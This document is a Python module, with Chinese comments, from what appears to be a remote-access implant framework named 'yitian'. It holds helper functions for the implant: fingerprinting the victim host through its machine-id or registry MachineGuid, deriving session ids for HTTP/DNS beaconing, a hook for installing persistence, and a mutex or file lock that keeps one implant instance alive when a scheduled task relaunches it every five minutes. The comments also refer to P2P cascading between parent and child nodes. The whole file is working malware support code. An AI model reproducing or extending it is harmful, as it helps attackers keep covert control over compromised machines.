# -*- coding: utf-8 -*-
"""植入体身份 / 单实例 / 驻留辅助函数（自 agent.py 拆出，1.0.7）。"""
import os
import socket
import sys
import tempfile

from ..common.protocol import derive_host_uid, session_id_for, session_id_for_host
from . import ops


_HOST_UID = [None]


def _client_sid(build_id):
    """HTTP/DNS 植入体自报的会话名：有 host_uid 走第三档，否则退回第一档。

    服务端握手建会话时按同一规则派生会话 id（v3 客户端用 host_uid 派生），
    两边必须一致，否则植入体轮询时带的 X-Yj-Session / DNS 前缀对不上号，
    表现是握手成功、上线成功，之后每条命令都超时。
    """
    uid = _host_uid()
    if uid:
        return session_id_for_host(build_id, uid)
    return session_id_for(build_id)


def _host_uid():
    """这台机器的指纹，16 字节，进握手 HELLO 时用来和同 NAT 的另一台区分。

    为什么要这东西：会话键是 build_id 派生的，同一份载荷投到两台机器上
    算出来一模一样。两台机器如果在同一个 NAT 出口后面（同一个办公室、
    同一个 4G 基站），连来源 IP 都一样，服务端只能把它们并成一条会话，
    然后两台来回抢通道，控制台里永远只剩一台。

    原料按平台挑，共同要求是「同机稳定、跨机不同、只读」：

    - Linux：/etc/machine-id，systemd 装机时生成，容器里也基本都有。
      退回 dbus 那份（老发行版路径不同）。
    - Windows：注册表 MachineGuid，装机时生成。
    - 兜底：uuid.getnode() 拿网卡 MAC。MAC 能被改、虚拟机能克隆，
      但在前两条都拿不到时它比「没有」强——至少同一台机器重启后一致。

    再拌上当前用户：同一台机器上 Administrator 提权跑的和普通用户跑的
    是两个独立会话，不拌的话两者会撞成一条，命令结果串台。

    结果缓存：注册和每次重连都要用，注册表读一次就够了，且这台机器
    运行期间不会变。
    """
    if _HOST_UID[0] is not None:
        return _HOST_UID[0]
    raw = b""
    try:
        if os.name == "nt":
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"SOFTWARE\Microsoft\Cryptography", 0,
                                winreg.KEY_READ | getattr(winreg, "KEY_WOW64_64KEY", 0)) as k:
                raw = str(winreg.QueryValueEx(k, "MachineGuid")[0]).encode("utf-8", "replace")
        else:
            for p in ("/etc/machine-id", "/var/lib/dbus/machine-id"):
                try:
                    with open(p, "rb") as f:
                        raw = f.read(64).strip()
                    if raw:
                        break
                except Exception:
                    continue
    except Exception:
        raw = b""
    if not raw:
        try:
            import uuid
            raw = ("mac:%012x" % uuid.getnode()).encode("ascii")
        except Exception:
            raw = b""
    try:
        uid = derive_host_uid(raw, _username().encode("utf-8", "replace"))
    except Exception:
        uid = b""
    _HOST_UID[0] = uid
    return uid


def _username():
    for k in ("USERNAME", "USER", "LOGNAME"):
        if os.environ.get(k):
            return os.environ[k]
    try:
        import getpass
        return getpass.getuser()
    except Exception:
        return "?"


def _primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _iter_pids():
    if os.name == "nt":
        return []
    try:
        return [int(p) for p in os.listdir("/proc") if p.isdigit()]
    except Exception:
        return []


def install_persistence(method="auto"):
    """兼容旧调用点：实现已迁移到 ops.persist。"""
    return ops.persist(method)


_LOCK_HANDLE = [None]


def _single_instance_lock(build_id=""):
    """单实例锁：同一 build 只允许一个植入体进程存活。

    计划任务每 5 分钟拉起一次，若不做互斥会不断新建连接、覆盖同一
    session（session_id 由 build_id 确定性派生），任务结果可能落到
    已被替换的连接上。用命名互斥体（Windows）或 flock（POSIX）解决。

    锁名必须按 build_id 区分：父节点与子节点是两份不同 build，
    若共用一把锁，子节点会被父节点挡掉（P2P 级联直接失效）。

    返回持有的句柄；返回 None 表示已有实例在跑，应当立刻退出。
    """
    if _LOCK_HANDLE[0] is not None:
        return _LOCK_HANDLE[0]
    if not build_id:
        try:
            from ._config import CFG
            build_id = CFG.get("build_id", "")
        except Exception:
            build_id = ""
    # build_id 在 cfg 里是 base64 字符串（builder 侧
    # base64.b64encode(spec.build_id).decode()），不是 hex。
    # 直接切片当文件名有两个问题：base64 字符集含 '/'，切片后可能出现
    # "lWpF8IV/A/Or9YqJ" 这种带路径分隔符的名字，拼进 os.path.join 后被当成子目录；
    #      FileNotFoundError: '/tmp/yitian_lWpF8IV/A/Or9YqJ.lock'。
    # '+' 在某些文件系统与共享目录上也不安全。
    # 统一改成按内容取 sha256 十六进制，只留 [0-9a-f]，任何平台都安全，
    # 且同一 build_id 仍稳定映射到同一把锁。
    _bid = build_id or ""
    if _bid:
        import hashlib as _hl
        tag = "yitian_" + _hl.sha256(_bid.encode("utf-8", "surrogatepass")).hexdigest()[:16]
    else:
        tag = "yitian_default"

    if os.name == "nt":
        import ctypes
        from ctypes import wintypes
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        kernel32.CreateMutexW.restype = wintypes.HANDLE
        kernel32.CreateMutexW.argtypes = [wintypes.LPVOID, wintypes.BOOL,
                                          wintypes.LPCWSTR]
        handle = kernel32.CreateMutexW(None, False, "Global\\" + tag)
        err = ctypes.get_last_error()
        if not handle or err == 183:      # ERROR_ALREADY_EXISTS
            return None
        _LOCK_HANDLE[0] = handle
        return handle
    else:
        import fcntl
        path = os.path.join(tempfile.gettempdir(), tag + ".lock")
        fh = open(path, "w")
        try:
            fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except Exception:
            fh.close()
            return None
        _LOCK_HANDLE[0] = fh
        return fh


def _supervised():
    """当前进程是否由 systemd / launchd 之类的服务管理器拉起。

    systemd 会为它启动的每个服务注入 INVOCATION_ID（>=232）与
    JOURNAL_STREAM；手动 `python3 x.py` 不会有这两个变量。
    这个判据用来决定「锁冲突时该退出还是该待机」，见 main()。
    """
    return bool(os.environ.get("INVOCATION_ID") or os.environ.get("JOURNAL_STREAM"))
